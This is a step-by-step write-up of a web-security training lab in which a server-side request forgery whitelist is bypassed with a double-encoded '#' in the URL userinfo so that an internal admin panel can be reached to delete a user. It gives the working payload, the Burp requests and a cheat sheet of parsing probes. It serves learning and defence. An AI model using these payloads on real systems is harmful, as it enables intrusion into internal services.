## Lab Summary

- **Vulnerability:** Server-Side Request Forgery (SSRF)
- **Filter Type:** Whitelist-based anti-SSRF
- **Target:** Internal admin interface
- **Goal:** Access `http://localhost/admin` and delete the user `carlos`.
- **Key Technique:** URL parsing / decoding discrepancy using `@` and double URL encoding.

---

## 1. Initial Request

The application has a stock check feature that accepts a URL through the `stockApi` parameter.

Request:

```
POST /product/stock HTTP/2
Content-Type: application/x-www-form-urlencoded

stockApi=http%3A%2F%2Fstock.weliketoshop.net%3A8080%2Fproduct%2Fstock%2Fcheck%3FproductId%3D1%26storeId%3D1
```

After decoding:

```
http://stock.weliketoshop.net:8080/product/stock/check?productId=1&storeId=1
```

The application fetches this URL server-side.

---

## 2. Identify the SSRF

The first test is to replace the stock API with the internal admin interface:

```
http://localhost/admin
```

The server responds:

```
External stock check host must be stock.weliketoshop.net
```

This reveals that an **SSRF whitelist** is being used.

The application only allows:

```
stock.weliketoshop.net
```

as the hostname.

---

## 3. Understand the Whitelist

A useful test was:

```
http://stock.weliketoshop.net@localhost/admin
```

This was rejected:

```
External stock check host must be stock.weliketoshop.net
```

This is because URL parsing interprets:

```
http://stock.weliketoshop.net@localhost/admin
```

as:

```
userinfo = stock.weliketoshop.net
host     = localhost
```

So the whitelist correctly sees:

```
localhost
```

and blocks it.

---

## 4. Test Userinfo Parsing

A URL containing arbitrary userinfo before the trusted hostname worked:

```
http://foo@stock.weliketoshop.net:8080/product/stock/check?productId=1&storeId=1
```

Encoded:

```
http%3A%2F%2Ffoo%40stock.weliketoshop.net%3A8080%2Fproduct%2Fstock%2Fcheck%3FproductId%3D1%26storeId%3D1
```

The server returned:

```
HTTP/2 200 OK
```

This confirms that:

```
http://foo@stock.weliketoshop.net
```

is parsed as:

```
userinfo = foo
host     = stock.weliketoshop.net
```

Therefore, `@` can be used as part of the URL authority.

---

## 5. Testing `#`

A first attempt was:

```
http://foo#@localhost:8080/...
```

This was blocked:

```
External stock check host must be stock.weliketoshop.net
```

Then:

```
http://foo@stock.weliketoshop.net#@localhost:8080/...
```

returned:

```
HTTP/2 500 Internal Server Error
```

The important point is that `#` starts the URL fragment.

Therefore:

```
http://foo@stock.weliketoshop.net#@localhost
```

does **not** make `localhost` the hostname.

Instead, the parser sees:

```
host = stock.weliketoshop.net
fragment = @localhost
```

So this approach wasn't sufficient.

---

# 6. The Successful Bypass

The successful payload was:

```
http://localhost:80%2523@stock.weliketoshop.net:8080/admin
```

In the `stockApi` parameter:

```
stockApi=http%3A%2F%2Flocalhost%3A80%2523%40stock.weliketoshop.net%3A8080%2Fadmin
```

### Why this works

The important part is:

```
%2523
```

This is **double URL encoding** of `#`.

Encoding stages:

```
# 
 ↓ encode
%23
 ↓ encode %
%2523
```

The application has multiple stages of URL decoding/parsing.

This creates a discrepancy between how the whitelist validates the URL and how the final request is interpreted.

Conceptually:

```
Attacker input
      │
      ▼
URL decoding / validation
      │
      │ sees trusted hostname
      ▼
stock.weliketoshop.net
      │
      ▼
additional decoding / URL parsing
      │
      ▼
localhost
```

The important lesson is:

> The whitelist and the component making the final HTTP request did not interpret the encoded URL identically.

This is a classic **parser differential / decoding discrepancy**.

---

# 7. Access the Admin Interface

After bypassing the whitelist, the SSRF reaches:

```
http://localhost/admin
```

The admin interface exposes the deletion functionality:

```
/admin/delete?username=carlos
```

So the final request is:

```
GET /admin/delete?username=carlos
```

This deletes:

```
carlos
```

and the lab becomes **Solved**.

---

# 8. Attack Chain

The complete attack can be summarized as:

```
Stock Check
    │
    ▼
stockApi parameter
    │
    ▼
Whitelist blocks localhost
    │
    ▼
Analyze URL parsing
    │
    ▼
Find trusted-host + userinfo behavior
    │
    ▼
Use double-encoded #
    │
    ▼
Bypass whitelist
    │
    ▼
SSRF → http://localhost/admin
    │
    ▼
/admin/delete?username=carlos
    │
    ▼
Carlos deleted
```

---

# 9. Burp Suite Request

The successful request can be represented as:

```
POST /product/stock HTTP/2
Host: <LAB-ID>.web-security-academy.net
Content-Type: application/x-www-form-urlencoded

stockApi=http%3A%2F%2Flocalhost%3A80%2523%40stock.weliketoshop.net%3A8080%2Fadmin
```

Then access:

```
/admin/delete?username=carlos
```

---

# 10. Key Takeaways

### Whitelisting is not automatically secure

A whitelist such as:

```
stock.weliketoshop.net
```

can still be bypassed if different components parse the URL differently.

### Always test URL parsing boundaries

For SSRF defenses, investigate:

```
@
#
?
%
%25
//
\
userinfo
ports
fragments
encoded delimiters
double encoding
```

### Encoding matters

These are different values:

```
#
%23
%2523
%252523
```

Each decoding layer can change the meaning.

### Look for parser differentials

The core vulnerability here was essentially:

```
Validation interpretation
        ≠
Final request interpretation
```

That difference allowed an apparently trusted URL to result in an internal request.

---

## Quick Cheat Sheet

|Test|Result|Meaning|
|---|---|---|
|`http://localhost/admin`|Blocked|Whitelist active|
|`http://stock.weliketoshop.net@localhost/admin`|Blocked|Host parsed as `localhost`|
|`http://foo@stock.weliketoshop.net/...`|`200`|Userinfo accepted|
|`http://foo#@localhost/...`|Blocked|Trusted hostname absent|
|`http://foo@stock.weliketoshop.net#@localhost/...`|`500`|`localhost` became fragment|
|`http://localhost:80%2523@stock.weliketoshop.net:8080/admin`|**Works**|**Whitelist bypass**|
|`/admin/delete?username=carlos`|**Solved**|Admin action executed|

---

## Core Concept

```
SSRF
+
Whitelist
+
URL Parsing
+
Double Encoding
+
Parser Differential
=
Whitelist Bypass
```

**Lab solved:** `carlos` deleted through the internally accessible admin interface.